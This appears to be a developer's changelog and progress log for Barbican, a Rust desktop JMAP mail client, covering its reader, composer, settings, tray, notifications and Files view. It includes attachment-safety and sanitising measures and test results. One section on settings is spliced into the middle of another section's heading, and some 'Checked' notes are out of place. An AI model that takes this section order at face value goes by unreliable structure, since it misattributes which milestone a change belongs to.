5. Fixed: the sign-in is remembered only after the UI hop took it (`app::confirm_sign_in`, on a worker); `begin_session` gets `None`. login.txt is still written by `begin_session` (it only prefills the form).
6. Fixed: `shot::allowed_path` refuses a final part that is a link (`symlink_metadata`).
7. Fixed: `jmap::api_url_ok` before every API request: https (or loopback http) and the base's own host or one under the same two-label domain. Other session URLs (upload, download, event source) are not checked yet.
8. Fixed: the sign-in fields blink (`blink_caret` with `("signin", i)`), `cx.animating` while one is focused.
9. Fixed: `sync_ime` marks the input method handled only once the field has a rect; it also runs at the end of a signed-out frame.
Checked: `cargo test` (1345 passed, 2 ignored + 1 passed); `cargo build --release`, no warnings; demo screenshot `u4b-shots\signin-probe2.png`. Not checked: the stuck-form sequence end to end (needs a real SSO), the caret blink on screen (screenshot only).

Last fixes: `jmap::api_url_ok` now needs exactly the base's scheme, host and port (no suffix rule; co.uk, github.io safe) and `url_template` (upload, download, event source) applies it too, so item 7's "other session URLs not checked" no longer holds. `drop_orphan` stops the session services while still holding the Shared lock. Checked: cargo test 1345 passed; release build, no warnings.

## U5

**Done** (with "## U8a settings view (v19-u8-settings, 2026-11-30)

Chosen after U6 because U7 is after the switch (UI-TOOLKIT-EVAL) and U8 needs only U4; it does not touch the composer (U6b runs beside it).

* Settings on the rail opens the view in the content area: the page list at the left (Bulwark's groups: top, Mail, Apps, bottom; it scrolls with the wheel), the page at the right in the toolkit's `settings::Form` (one page, no backdrop, small-caps headings). Pages and rows are `Settings::rows`, as in the old app; a change is applied and saved at once (`Settings::set`). `ui/settings_page.rs` (model, tests), `ui/window/settings_view.rs` (window side); window.rs has only the hooks.
* Text rows are applied when the keyboard leaves them or on Enter, not at each key.
* Close to tray: its switch is on Settings > Desktop app (`desktop.closeToTray`, read at each close). The default stays ON (`CLOSE_TO_TRAY_DEFAULT`): the owner decides.
* New: Notifications > "Show the message in notifications" (`desktop.notificationPreview`, default on). Off: a mail toast says only "New mail" or "N new messages", with no sender, subject or preview (Windows can show toasts on the lock screen); its buttons and its click are unchanged (`notify::without_content`, test).
* Start with Windows calls `desktop::setting_changed` (autostart) in a live session only; the demo and the automation refuse it with a line. The AI and admin pages, and the keys kept with the AI key (`ai.*`, `admin.key`, `spam.showClean`, `desktop.renderMode`), need the keystore: hidden or refused outside a live session (`ai::Config::load_local` reads the file without the keystore).
* Buttons: Sign out and Reset accessibility work; the rest say "not built yet (U8)". Multi-line rows (trusted senders, AI instructions, prompts) show an Edit button that says it comes later. Read-only values show on a button.
* A session end drops the page (it holds the account's lines) and goes back to Mail.
* Automation: `settings open|state|tabs|tab ID|rows|set N VALUE|press N|nav N|close`.

Checked: `cargo test` 1388 passed (5 new); release build no warnings; background demo (profile v19, never foreground): Desktop app page, close to tray off then on (the `desk` probe follows), Start with Windows refused in the demo, the preview switch off then `new-mail 1` gives "New mail" with an empty body, a text row typed and applied on Tab, the Edit line on trusted senders, Escape clears the line, Sign out from the Account page. Not checked: the list's wheel scroll (no wheel probe), a live session (keystore pages, autostart, update buttons), real mouse and IME input.

Review fixes (merged main 730305a with U6b first): keys reach the page only while the focus ring is on it (`Fid::Settings`; a press on the page or opening it puts it there) and a key the form does not use goes on to the window's shortcuts; Compose or a mailto from Settings opens the composer in the Mail view; Theme, Density, Mail layout and Toolbar position apply at once (`Act::Applied`); text typed is applied on every way out (reopening Settings, composer busy, a notification click); Start with Windows registers before it saves, so a refusal leaves it as it was; Escape in a text box puts back the old text. Checked: 1395 tests; demo: theme light/dark live, Tab x4 to Sign out then F6 + Enter does not sign out, Compose from Settings shows the composer.

Left (U8b and on): the settings search; the page list in the side pane as in `docs/mockups/settings-shell.html` (now in the content area; the folder tree stays); multi-line rows; the other buttons (export/import/reset, cache refresh, mailto registration, update check/download, contacts import/export, sender icons); the server pages (Out of office, Filters, Recover, Password) whose rows come from `server_settings` loads not yet wired; account lines in a live session beyond the remembered client; reminder toasts still show the event title with previews off; notices, notification centre, update banner, command palette, shortcuts sheet (the rest of U8).

## U5 tray and notifications" below). Where the review notes further down say otherwise, that section is the current state: the risky-attachment question is a modal dialog now.

Built (reader on mdshared-ui 30f3dcd, `native_children(true)`):
* `src/ui/webview.rs`: the HTML view is a hidden, unfocused wry =0.57.2 child (`build_as_child`, `register_child_with_bounds`), fed by `msgload::fetch_for_open` + `prepared_body`. One shell page; each message is revealed by sequence number (`ready:N` / `revealed:N` over IPC). Link policy (`link_action`: browser / compose for mailto / refuse), navigation lock (`navigation` over `mailview::nav_decision`), links-off carried from the open page (`actions::links_off_at_open`). Shortcuts in the page come back through `AcceleratorKeyPressed` (`accel_key`; copy, select all, cut, paste, undo and redo stay with the page). Screenshots composite `CapturePreview`, so they hold the real page.
* Menus, the move picker and the composer placeholder over the page: the child is parked and a still from `capture_child(Parent)` is drawn in its place (`reading::web_before_draw`).
* Banners on the infobar: remote images blocked (Show images, Always from this sender), phishing, spam verdict, read receipt (Send receipt, Ignore), invitation (Accept, Maybe, Decline), list unsubscribe (Unsubscribe, Dismiss). Bars with more than 2 actions draw their own button row.
* `src/ui/actions.rs` + `src/ui/window/reading.rs`: reply, reply all (split button with a menu), forward open a draft placeholder (`actions::draft_for` over `compose::start`); archive, delete, move (picker over the folder tree), tag, read/unread, star, spam, phishing report. Local first (`run_local`: confirm, toggle, `mail::count_deltas`/`adjust_counts`, `apply_local`), then `apply_remote` on a worker; a failure undoes the counts and reloads. Context menus on the reader and the list; More menu.
* Attachments: cards with thumbnails behind `ThumbGuard` (signed in, one at a time, failures remembered), open (temp file), save (`automation::save_file`), Download all (zip).
* Thread view: first message, "N more", last two; a row opens that message.
* Keyboard: the mail shortcuts in list and reader, F6 into the page, Escape closes menus, picker and draft.
* Demo: six special Inbox messages (newsletter with remote images on 127.0.0.1:9, phishing, invitation, a three-message thread with an image, a PDF and a receipt request). Automation: `reader`, `act`, `tool`, `reply-menu`, `ctx`, `menu-pick`, `picker`, `move`, `tag`, `tag-menu`, `compose`, `draft close`, `banner`, `att`, `thread`, `link`, `web-key`, `web-nav`.
* Layout deviation from the mockups: the HTML view is a fixed slot with its own scroll bar under the header and banners, not one scroll for the whole reader.

Checked: `cargo test`: "test result: ok. 1356 passed; 0 failed; 2 ignored" (+ versioninfo "1 passed"); `cargo build --release`, no warnings. Unit tests for link policy, navigation, links-off carry-over, banner steps, action to write mapping, reply recipients, count updates (`run_local` against an installed cache), the picker and the thumbnail guard. In the background demo app (never focused): screenshots in `scratch-u5\shots\` (u5-1 images blocked, u5-2 images shown, u5-3 phishing, u5-4 menu over the page, u5-5 thread + attachments, u5-6 invitation, u5-7 composer placeholder, u5-8 move picker), all real pixels (page through CapturePreview, the still through capture_child). Counts moved as expected (Inbox unread 23 to 22 on open; archive 1200 to 1201, Inbox 1800 to 1798).
Network: before the demo used loopback, "Show images" made WebView2 try images.news.example.net (a reserved name) once. The demo now points at 127.0.0.1:9, so nothing leaves the machine.

Not checked: the live paths (`fetch_for_open`, `apply_remote`, invite answer, receipt, phishing report, unsubscribe, load full message) against a real server; the source view and attached .eml in the UI; F6 into the page in a focused window (the test window never takes focus); a real mouse over the page; save to a user-chosen place.

Toolkit asks:
1. InfoBar with more than 2 actions (the invitation has 3; Barbican draws its own row).
2. Thumbnails from bytes or a blob (the toolkit's thumbs take a path).
3. Capture of a child that is covered or off screen (now the still must be taken before the cover).
4. Menu submenus (Tag is a second menu).
5. A way to draw a painter layer (toast, menu) above a native child without parking it.

U5 review fixes (on e28be68):
* Attachment open: `platform::risky_attachment` (denylist of the last extension, trailing dots and spaces dropped, plus Windows `AssocIsDangerous`); a risky type is only opened when the same press comes a second time (status-line question, the app's existing confirm pattern, not a modal dialog); every opened file goes in its own `open-*` folder (`platform::fresh_open_dir`: no overwrite, no "in use") and gets `Zone.Identifier` ZoneId=3 (`mark_from_internet`; a risky file that cannot be marked is not opened). The Files view (`files.rs:503`) has its own open path and was not touched.
* Shadow roots: `sanitize_pass` drops `<template>` tags and every `shadowroot*` attribute; the WebView also cancels any frame navigation that is not `about:srcdoc` / `about:blank` (`add_FrameNavigationStarting`), cancels downloads (`add_DownloadStarting`) and has the default context menu off.
* Phishing report success: `phishing_done` (reader banner, `links_off_now`, page shown again, move to Junk locally with count deltas, then reload folders and sync the list).
* LINKS_OFF: `set_current` now sets the switch from the body state (None: off), so it follows the message even without an HTML page.
* Load full message: only the body is replaced (thread and banner state stay); the automatic receipt is marked sent (`mdn::mark_sent`) before its worker starts and unmarked on failure.
* `count_deltas`: a message already in the target (among several folders) gets nothing added to it.
* Notes: opened attachments stay in `%TEMP%\Barbican*\open-*` until sign-out (nothing sweeps them on exit); after "Show images" WebView2's HTTP cache under the profile's webview folder keeps the remote images until sign-out removes that folder.
* Not done: the Tag menu as a `submenu::Cascade` (available at 30f3dcd, but it needs the window's pointer, key, wake-up and draw routing changed, which cannot be checked without the focused window); a modal confirm dialog for risky files.
* Checked: `cargo test` "test result: ok. 1362 passed; 0 failed; 2 ignored" (+ versioninfo "1 passed"); `cargo build --release`, no warnings. New tests: shadow roots and templates, frame navigation rule, links switch, risky names, fresh folders and the Zone.Identifier stream, receipt marking, count deltas. Not run: the GUI paths (frame cancel, download deny, phishing move) in the demo window.

U6 (compose) needs: `actions::Draft` (kind, to, cc, bcc, subject, the message it answers) is what reply, reply all and forward hand over now; `compose::start` already resets the compose state; mailto links in the page arrive as `LinkAct::Compose`; the reply split menu and `Kind` are in place. The placeholder dialog (`reading::draw_draft`) is to be replaced by the composer.

### popup pointer routing (v15-menu-hover)

* `ui/popup.rs` is the one answer to "does an open popup own this pointer event": window menu (its rect; all of the window until placed; presses, releases and the wheel anywhere while it is open), field edit menus and dialogs (the whole window). `window.rs` `menu_event` routes the menu; `after` drops the hover, presses and drags when any popup opens; scrollbars use `content_pointer`. A move beside an open menu still hovers what is there (per the brief).
* Also fixed: the sign-in fields' edit menus were never drawn and did not get presses first; the search field's edit menu now parks the HTML view like the other popups.
* There are no dropdowns, flyouts or cascades of Barbican's own yet (the Tag menu is a second `Menu`).
* The toolkit will add `route_pointer(..) -> { over, changed }`; switch to it at the next pin bump.
* Checked: `cargo test` 1378 passed, 2 ignored (+ versioninfo 1 passed); `cargo build --release`, no warnings; background demo, screenshots in `barbican-wt\scratch-menuhover\` (context menu over Delete, move picker). Not checked: a real mouse, the field edit menus and the sign-in menus on screen (automation has no right click), the risky-attachment dialog on screen, Linux.

## Toolkit pin 1a70cd7 (v16-pin, 2026-11-30)

* Pin 30f3dcd -> 1a70cd7 (#112 background windows, #113 sections append, #116 field keys, #117 tip_beside/small badge, #111 K9 textarea, #119 DirectWrite on by default, #123 seltext LongText, #124, #125 popup routing). Built with no code change needed.
* Background windows: `host::Config::background(background::wanted())`; our `WS_EX_NOACTIVATE` workaround is gone. Maximize, minimize, title double click, hide to tray and show from the tray now run in the background window too (the host never activates it). Still skipped there: `focus_window`, the system move loop from a synthetic press, `set_maximized` at start, native focus into the HTML view.
* Popups: the window menu uses `Menu::route_pointer` / `route_wheel` (wheel only over the menu now); `ui/popup.rs` keeps what the toolkit does not cover (dialogs, field edit menus, a menu not placed yet).
* DirectWrite text is on (toolkit default); the owner decides whether to keep it.
* Left for later: `seltext::LongText` for the plain-text reader (press, drag and keys need the painter's lines; the window's event path has no painter), `tip_beside` and small badges for the rail, `Sections` append/remove for paging and moves, re-export of `mdshared_text` Image (toolkit, queued).
* Checked: cargo test 1378 passed; release build no warnings; background demo: menu hover over the list clean, maximize, close to tray and tray open, never foreground.

## U6a composer (v17-u6, 2026-11-30)

Built (plain text first; the composer takes the content area, as `docs/mockups/compose-new.html`):
* `ui/composer.rs`: the form (From when there is a choice, To, Cc/Bcc behind a link, Subject as `FramedField`s), the body as the toolkit's `textarea::TextArea` (K9, Tab moves focus), attachment chips with remove, Send, Attach, Discard, Close, a note line.
* `ui/window/composing.rs`: open from Compose, reply / reply all / forward (`compose::start`, the quote in the body), mailto links (to, cc, bcc, subject, body); identities read from the server (`Client::identities` -> `compose::set_identities`, the From menu, the signature while nothing is typed); draft autosave on `Timer::Autosave` (`autosave` rules, `Client::save_draft`, `set_draft_id` generations); Send through `compose::check_send` (recipients, confirmations, warnings, typed recipients committed) and `Client::send_message` with the undo hold; Undo (Ctrl+Z or `composer undo` while the status says so) cancels the submission and reopens the composer; Close saves a draft unless untouched; Discard destroys the saved draft; Attach uploads picked files (`compose::upload_files`).
* The body reaches `compose` as an `rte` document (`Composer::sync_body`), so check, save and send are the old code paths.
* Fixed: a reply to an HTML-only message quoted its markup (JMAP lists the HTML part as textBody): `compose::quoted_of` now treats such a text body as HTML (test).
* Safety: no account switch or sign-out while a composer is open; `sign_out` drops the composer and the undo; no send, save, attach or undo outside a live or demo session (`compose_offline`).
* Demo: nothing goes out; `composer outbox` lists what would have been sent and saved. Automation: `composer new|state|set to|cc|bcc|subject|body|send|save|close|discard|attach|undo|outbox`.

Review fixes (cc-reviewer, 2026-11-30): the composer only in the Mail view (events and focus stops too); every session end (sign-in needed, a new session, a demo account switch) drops the composer, the undo and the identity list; one composer at a time (Compose, reply and mailto say so instead of replacing it); a late send, identity or upload answer acts only on the composer it was for (autosave generation); undo restores the server's restored draft id, From, the override and `compose` state (`compose::snapshot`/`restore`), and is refused over an open composer; Ctrl+Z wired; a held Ctrl+Enter sends once (no repeat confirming a warning); a stopped queued send frees the composer; the identity override goes out as From (`from_custom`); a From the user picked survives late identities; demo identities only in the demo; Escape closes only from inside the composer; Close only waits on a save. Left: the undo window is `sendDelaySeconds`, not the server's maximum hold.

Not built in U6a (U6b below): recipient chips, rich text, schedule send, find, reopening drafts, the "N" shortcut, a clickable Undo, quitting with an open composer.

## U6b composer, second part (v18-u6b, 2026-11-30)

Built:
* Recipient chips (`ui/composer.rs`): To, Cc and Bcc hold the committed list (`Composer::recip`, the `chips`/`recipients` comma list with groups in group syntax); the field holds what is still typed. A comma, a semicolon or Enter makes a chip; a pasted list becomes chips at once; leaving the field commits an address (partial text stays while suggestions are open, `chips::blur_commits`); Backspace in an empty field selects the last chip, the next removes it (Delete too); a chip's cross removes it; a double click opens a group into its members or puts a person back to be edited. Invalid chips are red, groups accent, external recipients (outside the own domains, the login's domain until the session's addresses are known) in the warning colours.
* Suggestions: `chips::suggestions` from the address book and the last 300 sent messages (`chips::fetch_sources`, read for each composer on a worker; the demo has `demo::recipients`: its people, a "Project team" group, two recent addresses). A list under the field: Up/Down, Enter or Tab take the highlighted one (Bulwark's default pick), Escape closes, a click takes one.
* Find in the body: Ctrl+F (the text area's `Outcome::Find`, or Ctrl+F anywhere in the composer) opens a find bar seeded with a one-line selection: "2 of 4" / "No results", Enter / Shift+Enter, the arrows, Escape or the cross closes it (the toolkit's `set_find`/`find_next`).
* Schedule send: the clock arrow joined to Send opens Bulwark's presets (`schedule::preset_rows`); a pick goes through `check_send` with the time (the pick is the confirmation; a scheduled send has no undo; the status says when). A save in flight queues it (`Queued::Schedule`).
* A draft from Drafts opens in the composer (`message_landed`: a `$draft` message, no composer open, the Mail view) through `compose::start_draft`: recipients, subject, text, attachments, threading, the draft's sender; it counts as saved until edited, and the next save replaces it. Fixed: a plain-text draft lost its line breaks (JMAP lists the text/plain part as htmlBody too; `draft_body` read it as HTML; test).
* Quitting (tray Quit, the installer's signal, the window's close without the tray) with a composer holding content saves the draft first and quits when it is saved; a failed save, or none within 15 s (`Timer::QuitWait`), shows the window with "Quit again within a minute to quit without it" (old desktop.rs rule).
* Undo send: the status line says "Message sent." with an Undo link (`Target::Undo`) while the hold lasts; Ctrl+Z still works.
* "c" opens a new message (Bulwark's Compose key; Mail view, outside the search field, off with `singleKeyShortcuts`); the tray's New message opens the composer.
* U6a gaps: a send before the identities arrived asks for them again and says so instead of letting the server pick the sender; a send with no answer for 60 s (`Timer::SendWait`) gives the composer back saying the message may still go out (a late answer is then only reported: "The server sent the message after all").
* Automation: `composer type FIELD TEXT | pick [N] | backspace FIELD | blur | find TEXT|next|prev|close | schedule [N]`; `composer state` has chips, typed text, suggestions, the find count; the closed state says whether the Undo link shows.

Review fixes (2026-11-30): a draft opens in the composer only from the active login's own account (not a unified row of another login, not a shared account: its id would be saved over and destroyed in this one) and only when it is plain text (an HTML draft stays in the reader until rich text exists); quitting while a send, save or discard runs (a send queued behind an autosave too) waits for it instead of saving over the queued send, and a failed or unanswered send asks to quit again; each send has its own token (`CompState::send_seq`), so a timed-out send's late answer is not taken for a resend's; a session's end clears a pending quit; "The server has no sending identity" when the server lists none; a late "sent after all" answer stops autosave.

Needs the toolkit (asks):
1. Rich text in `textarea::TextArea` (or a rich editing area beside it): styled runs (bold, italic, underline, strike, colour, size, links), lists and quotes as paragraph kinds, and inline images as objects in the text with their own size, plus an HTML import/export hook. Without it the composer stays plain text: no format bar, no inline images, a reopened HTML draft comes back as its text (and is saved as plain text once edited). The old `rte` model and its HTML import/export are still here to feed such an area.
2. A date and time picker control, for schedule send's "Pick a date and time" (only Bulwark's presets are offered now).
3. A chip/token-field control would replace the hand-drawn chips (keyboard focus on a single chip, Left/Right between chips).

Left: the custom time for schedule send (toolkit ask 2) and the server's maximum hold (`maxDelayedSend`) check; suggestions are read once per composer, not refreshed after 10 minutes; the input method's caret still does not follow the body caret between focus changes; the suggestion list is drawn inside the composer (not a popup, so it cannot leave the content area).

Checked: `cargo test` 1389 passed (7 new composer tests, 1 draft test); release build no warnings; background demo (never foreground): typing "ad" suggests Ada Fernwood and Noor Haddad, Down moves the highlight, pick, a group pick, "x@other.test," becomes a chip, "bad" an invalid chip, external mark on x@other.test; find "one" in a body gives "1 of 4" then "2 of 4" with the marks drawn; schedule preset 0 queued the message for the next morning (outbox `at=`), status "Scheduled to send at …"; Send then a click on the Undo link brought the composer back and took the message out of the outbox; a draft from Drafts opened with its recipient chip, subject and line breaks; "n" (now "c") opened a new message; window close with close-to-tray off and an edited composer exited cleanly (exit 0). Not checked: anything against a real server (contact and sent-folder sources, scheduled submission, a reopened live draft, the quit save's wait, the identity retry, the 60 s send wait); real typing and mouse in the chips; the quit's failure path (the demo's save cannot fail).

Checked: `cargo test` 1383 passed (4 composer tests, 1 quote test); release build no warnings; background demo: new message typed, autosaved after 2 s, sent (outbox), undone (composer back), discarded; reply opens with sender, Re: subject and a text quote; Attach adds a chip; Close saves a draft; never foreground. Not checked: a real server (identities, save, send, undo, upload), real typing with a mouse and an input method in the body.

## U8b settings, second part (v20-u8b, 2026-11-30)

First, U8a/U6b follow-ups (own commit): a send queued behind a save and then stopped (bad address, a confirmation) refuses a pending quit; a draft with no body (empty htmlBody) counts as plain; a Mail layout change does what the automation's `pane` does (reader closed, reopened beside the list); quitting applies a typed settings text row.

Built:
* The owner rejected U8a's look (each page a centred dialog card with a Close button). Now as `docs/mockups/settings-shell.html`: the page list (with the mockups' icons and an accent bar) and "Search settings" are in the side pane (the folder tree and the account head step aside; folded, the list goes back to the content area's left); the page is inline in the content area: title and the mockup's subtitle at the top left, headings in sentence case, each run of rows framed as a card, a left-aligned column. The toolkit's `settings::Form` draws only as a dialog card, so the card is placed so its body is the column and everything else (its title, frame, footer, Close) is clipped; Tab skips the hidden Close, Escape no longer leaves the page.
* "option.label" on Notifications > Push relay: the schema extractor copied Bulwark code as option text. Such options are dropped (`settings::unresolved`), so the row goes (Barbican has no push relay); a test walks every page for placeholders.
* Search: the list keeps the pages with a match (name, label, help, choices), the page shows the matching rows with their headings, the first match opens. Down/Tab/Enter go to the rows, Escape clears.
* Multi-line rows: Edit opens an editor in place of the rows (toolkit `TextArea`, Save, Cancel, Ctrl+Enter, Escape); the row's help shows the first line. Privacy > Save changes (trusted senders in the address book) calls `trustbook::apply_pending`.
* Server pages, the JMAP way, through the old `server_settings` (VacationResponse, Sieve, recovery, Stalwart account security, quota, identities): in a live session the page's data is read on a worker when shown (`settings_server_load`), edits and buttons go to `server_settings::edit`/`button` on a worker, then the page is read again. Filter rules show as switches. The demo shows "Not in the demo" on them.
* Reminder toasts with "Show the message in notifications" off say "Calendar reminder", without the event or calendar (`notify::reminder_without_content`, test).
* Buttons: Export settings (JSON), Import settings (applied at once), Reset settings (press twice within 5 s), Refresh cached data, Refresh sender icons.
* Automation: `settings search TEXT | lines N | lines-set TEXT | lines-save | lines-cancel`.

Checked: `cargo test` 1398 passed; release build no warnings; demo (profile v20, never foreground; screenshots beside the mockups rendered headless): Notifications, Appearance, Account, Security, General, Out of office pages; search "tone"; trusted senders edited and saved (local list); Reset twice. Not checked: anything against a server (the server pages, their writes, trusted senders in the book, the reminder toast on screen); export/import dialogs (automation queues no path); real mouse, wheel and IME in the search field and editor.

Toolkit asks: `settings::Form` drawn inline (no card, title or Close; a given width, the mockups' 820 px; no 760 px height cap, so the rows reach the bottom), cards around groups with rounded corners and a card fill, indented child rows, a theme picker and layout picker row; a dropdown menu that may leave the form's body (it is clipped to the column now).

Review fixes (after merging main 679a29c): typed text and the multi-line editor follow their row by key and page (a rebuilt page cannot move an edit to another row; a gone row saves nothing; a search or page change closes the editor); a server-backed page is read when Settings opens and whenever the shown page changes (search too), and its rows and server buttons refuse changes until that read lands (`Page::server_ready`, `SERVER_WAIT`); server writes run one at a time in order on one worker (Sieve rebuilds); Import takes only a Barbican export, Bulwark's wrapped export or a flat object recognised as Bulwark's, checks each value against its row's kind and choices, leaves out unknown keys and the AI keys, merges, and no longer writes the assistant's file; typed text flushed by a page change still reaches `settings_act` (server rows included); Reset and Import re-register Start with Windows (live only), Reset's confirm says sync comes back on and pushes the defaults; leaving Settings forgets typed passwords and secrets; the editor gets no keys while the search field has them; F6 skips the hidden head, Compose and tree; search matches button text; the Appearance palette icon; Backup pinned at the foot of the list. Tests: 1412.

Recheck fixes: the server write worker catches a panicking job, says so and goes on; page reads go through the same ordered queue as writes; a page accepts server changes only after a read that succeeded; Import keeps tags, pinned folders and calendar colours (checked by type). Tests: 1413.

Left (U8c): notification centre, command palette, shortcuts sheet, update banner; contacts import/export, mailto registration, update buttons (still "not built yet"); the Sync with address book switch does not run `trustbook::toggled`; the mockups' account cards (accounts list, colour, storage bar) and theme/layout pickers; the search field's keyboard place in the F6 order.

## U5 tray and notifications

**Done.** Close to tray is ON by default (`desktop::CLOSE_TO_TRAY_DEFAULT`; the old app's was off) until U8 adds the toggle; a stored `desktop.closeToTray: false` is kept. The tray icon is always there while Barbican runs; Quit is in its menu. Automation and demo stay inert. U8: add the toggle and decide the default.

Review fixes first (on 8f0bf34):
* Risky attachment: a real modal question ("Open anyway", `actions::RiskyAsk`): the second click of a double click and anything under 600 ms are ignored, it expires after 10 s, `show_body` / `reader_closed` take it down; Cancel is the keyboard default. Replaces the "press twice" confirm described above.
* Save and Download all mark the file (`platform::save_from_internet`, ZoneId=3; Barbican extracts no zips itself, Explorer carries a zip's mark to what it extracts). Denylist extended. The WebView is not created when it cannot be locked down. `links_off_now` also calls `set_links_off(true)`. A phishing report from Junk keeps the row (`actions::phishing_local`).
* Demo: the phishing message has `invoice.pdf.hta`; the demo's report applies the local move (it is reached on a message not yet marked: `ctx`, `menu-pick report p`, `banner phish confirm`).
* "Opening a0-inbox-m0 left Inbox unread at 23": it is already read in the demo data (`demo::seen`). Not a bug.

Tray and notifications:
* `ui/desk.rs` (decisions, tray and badge state, tests) and `ui/window/system.rs` (the window's side). Toolkit `tray` at 30f3dcd (`new_within`, menu Open / New message / Check mail / Quit, click shows the window); taskbar overlay through `platform::win::set_overlay`, redrawn 1.5 s after start and after a show.
* Badge: active Inbox unread plus the other accounts with `unreadBadgeAllAccounts` (`unified::refresh_other_logins` is now wired).
* Close to tray (`desktop.closeToTray`), start in the tray, the installer's quit signal (`start_quit_listener`) and the process app id are wired.
* Mail toasts: gate in `app::new_mail_note` (setting, Do not disturb); `NOTIFIED` is per account. Buttons act only in the account that got the message, in the message's own folder, never the open one. A toast cannot ask, so with Confirm before deleting or `deleteAction=permanent` (Delete), or Confirm before archiving (Archive), the button only opens the message in the window (`desk::ask_first`). Click: account, folder, message. `notify`'s live toast list was thread-local on a worker that ends, so activations would have been lost: now process-wide.
* Reminders: `reminders::Runner` driven by the window (`Timer::Reminders`), toasts with Open and snooze 5/10/15 (the context carries the login; another login's toast changes nothing); Do not disturb keeps the toast away, the status line still says it. `reminders::desktop_notify` (notify-rust) is gone. Server notices show on the status line (`Timer::Notices`), when it is empty or unchanged for 10 s.
* Automation: nothing reaches the desktop (`Desk::inert`: no tray icon, overlay, toast, hide or focus). Probes: `desk`, `tray click|open|new|check`, `window close`, `close-to-tray on|off`, `new-mail [N] [dnd]`, `reminder`, `notes`, `note-activate`.
* New direct dependency `mdshared-text` (same rev) for the tray's `Image`.

Checked after the last round: `cargo test` "test result: ok. 1374 passed; 0 failed; 2 ignored" (+ versioninfo "1 passed"), `cargo build --release` with no warnings; the demo run below was made before them.

Checked: `cargo test` "test result: ok. 1370 passed; 0 failed; 2 ignored" (+ versioninfo "1 passed"); `cargo build --release`, no warnings. Release exe, demo + automation, profile u5desk, never foreground (scripts in `barbican-wt\scratch-u5desk\`): risky question (too-soon press ignored, Escape, open writes the file, expiry); report from Inbox and from Junk; badge 52 to 51 to 50 through toast Mark read / Archive / Delete; close to tray then toast click shows the message; DND quiet; Inbox toast; reminder toast and its buttons; tray commands; close with close-to-tray off exits.

Not checked: a real tray icon, overlay, toast, hide/show or focus (would show on the owner's screen); anything against a server (live toast actions, reminders, notices, other-account counts, new-mail check); start in the tray; the installer's quit signal; a WebView lock-down failure.

Left:
* For U8 settings: a choice to keep the message preview (and subject) out of toasts, which Windows can show on the lock screen.
* No settings view yet, so close to tray cannot be turned off in the UI (U8).
* A second launch while hidden in the tray only prints "already running": no raise (`instance::listen`, mailto hand-off, is not wired either).
* A toast clicked for another account works in the demo only; live account switching is not built. Reminder "Open" only says the calendar is not built. Share notices have no calendar or address book names.
* A toast clicked after Barbican quit does nothing (no COM activator, as before). The overlay is not redrawn after an Explorer restart until the count changes.

Toolkit asks: `mdshared-ui` re-export of `mdshared_text::image::Image` (or a tray icon from raw RGBA); the taskbar overlay badge in the toolkit; a host option to show/focus without activation for test runs. The toolkit says its tray's clicks and menu were never used by a person.

## v21 Files view and Attach from Files (v21-files, 2026-11-30)

**Built** (not merged): the rail's Files opens `ui::files_page` (the page: breadcrumb, toolbar,
rows, quota foot) through `ui/window/files_view.rs` (loading, workers, demo, `files` automation
command). The data layer is the old app's `files.rs` / `files_x.rs` (FileNode, both the 0.16 and
the draft-18 shape).
* Browse folders (double click, Enter, Backspace / Alt+Up, the breadcrumb), the trash
  (`.Trash`, Restore, delete for good there).
* Upload: picked files, streamed from disk (`Client::upload_file_to`, a sized body read from the
  file; `files_x::run_upload` uses it, so folder uploads stream too); a taken name gets a number.
* Download: streamed into a part file beside the target, moved into place when whole, marked as
  from the internet. Double click opens a file in its program unless `risky_attachment`.
* Rename (F2), Move (a folder list), Delete (to the trash; for good in the trash or a shared
  drive), New folder.
* Quota line: `Client::files_quota`, an octets quota whose `types` hold FileNode, else the mail
  one (Bulwark files-app); nothing when the server reports none.
* No `urn:ietf:params:jmap:filenode` capability: the view says so and offers only Refresh; the
  composer's From Files says so in its note.
* Composer "From Files" (Bulwark file-picker-dialog): a modal picker over the composer with its
  own folder, check boxes, Attach (n). The FileNode's blob goes on the message as it is; a file
  of another account is copied first with Blob/copy. Nothing is uploaded again.
* Public links: cut (owner 2026-12-02: the Stalwart fork's file sharing is scrapped). The
  dormant "Get public link" hook was removed in v31-nolinks; sharing with users (shareWith) stays.
* Demo: account 1 has folders, files and a trash item; account 2 an empty drive; account 3 no
  file storage. Changes are applied to the nodes in memory (`demo_set`, a FileNode/set applier).

**Left:** the Files sidebar (Favorites, Recent, Shared with me), grid view, sort and search in the
view, preview, cut/copy/paste, duplicate, zip download, folder upload and drag and drop, the
upload conflict dialog (keep both is the default), a context menu, progress for long jobs,
live updates while the view is open, a confirm before delete for good.

### v21 review fixes
* Open: the cleaned name (`safe_file_name`) is checked; the file streams into its own
  `fresh_open_dir()` folder and is marked (`open_copy`); a risky type is never opened from Files.
* Delete for good (the trash, a shared drive) asks first; the same Delete again confirms.
* The picker closes only on a press beside it; the streamed upload fails when the file cannot be
  read again; the download's part file is a `PartGuard`; a vanished move target is no move; a
  reload asked while one runs follows it; the Move list has the keys while open; no F2 in the trash.

## v24-c (composer and identities against their mockups)

- Checker: compose-new, compose-identities, compose-send-warnings now fill the composer like the mocks
  (chips with an outside recipient, Cc, subject, body, two attachment cards, the From flyout with a
  masked address, the outside-recipient warning). `-light` variants of the three. Probes: new 33,
  identities 13, send-warnings 11, each dark and light, all pass. New automation: `composer attachdemo
  NAME KB`, `composer pref KEY on|off`; the demo has one masked address and its own addresses.
- Changes: head 45 (hairline at 84), tray 49, split Send (square inner corners, 1 px gap), footer
  controls on the mock's rows, From row text 12 px after the avatar, chips as the kit token (no x
  until hover or selected), toolkit underline edge, semibold Subject, body line height 1.6, From
  flyout 440 / 8 px in / heading row, links at the right edge, dialog title 17 px, 14 px gaps, 1 px
  border inset, icons per warning row, focus ring in the dialog only after a key.
- Not done: TokenField (its chips would need the same outside colour, suggestions and keyboard
  hooks the composer owns; no gain). Two-line menu rows (52 px, mock rows are 32 with a 20 px tile).
  Rich text bar, priority, emoji, templates, contacts button, upload progress, several warnings at
  once, a schedule dialog (compose-schedule) and an inline reply (compose-inline probe fails: the
  reply opens the full composer) are features. The Subject field shows the toolkit's clear x.
- Other lanes: the content pane starts 1 px left of the mock (hairlines from x 283, mock 284) in
  the shell; the dialog footer is 1 px shorter than the mock's (toolkit DIALOG_FOOTER).
- Backdrop: in the headless shot it covers the sidebar, rail and title row exactly as the mock.

## v24-s settings on the toolkit's inline layout (v24-s)
